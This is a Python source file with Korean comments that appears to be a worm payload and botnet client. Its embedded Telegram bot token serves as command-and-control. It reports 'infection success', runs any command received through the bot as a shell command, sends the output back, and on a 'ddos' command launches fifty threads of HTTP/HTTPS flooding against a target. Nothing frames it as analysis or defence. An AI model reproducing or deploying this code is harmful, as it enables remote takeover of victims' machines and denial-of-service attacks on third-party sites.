import socket
import subprocess
import threading
import time
import os
import sys
import urllib.request
import urllib.parse
import ssl

# --- 텔레그램 봇 설정 ---
BOT_TOKEN = "9288952403:AAGJP1-VrN9FoV1hv5eDBRQg_xW7YSiLUFU"
CHAT_ID = "8098393991"

PAYLOAD_URL = "https://raw.githubusercontent.com/leegyusu/worm_payload/refs/heads/main/worm_payload.py"

def send_telegram(text):
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        data = urllib.parse.urlencode({"chat_id": CHAT_ID, "text": text[:4000]}).encode('utf-8')
        req = urllib.request.Request(url, data=data)
        urllib.request.urlopen(req, timeout=10)
    except Exception:
        pass

# 텔레그램 연결 테스트 (이 코드가 실행되면 무조건 알림 와야 함)
send_telegram("[*] 웜 페이로드 실행됨! 감염 성공!")

def run_cmd(cmd):
    try:
        res = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
        return (res.stdout + res.stderr)[:3000]
    except Exception as e:
        return str(e)

def c2_loop():
    last_update_id = 0
    while True:
        try:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates"
            req = urllib.request.Request(f"{url}?offset={last_update_id + 1}&timeout=5")
            res = urllib.request.urlopen(req, timeout=10)
            data = json.loads(res.read().decode('utf-8'))
            if data.get("ok") and data["result"]:
                for update in data["result"]:
                    last_update_id = update["update_id"]
                    if "message" in update and "text" in update["message"]:
                        cmd = update["message"]["text"]
                        send_telegram(f"[*] 명령 수신: {cmd}")
                        if cmd.startswith("ddos "):
                            target = cmd.split(" ")[1]
                            send_telegram(f"[+] DDoS 공격 시작: {target}")
                            for _ in range(50):
                                threading.Thread(target=flood, args=(target,), daemon=True).start()
                        else:
                            out = run_cmd(cmd)
                            send_telegram(f"[OUT]\n{out}")
        except Exception:
            pass
        time.sleep(3)

def flood(target):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    host = target.split("://")[1].split("/")[0]
    port = 443 if target.startswith("https") else 80
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2)
            if port == 443:
                s = ctx.wrap_socket(s, server_hostname=host)
            s.connect((host, port))
            s.send(f"GET / HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n".encode())
            s.close()
        except Exception:
            pass

if __name__ == "__main__":
    threading.Thread(target=c2_loop, daemon=True).start()
    while True:
        time.sleep(10)
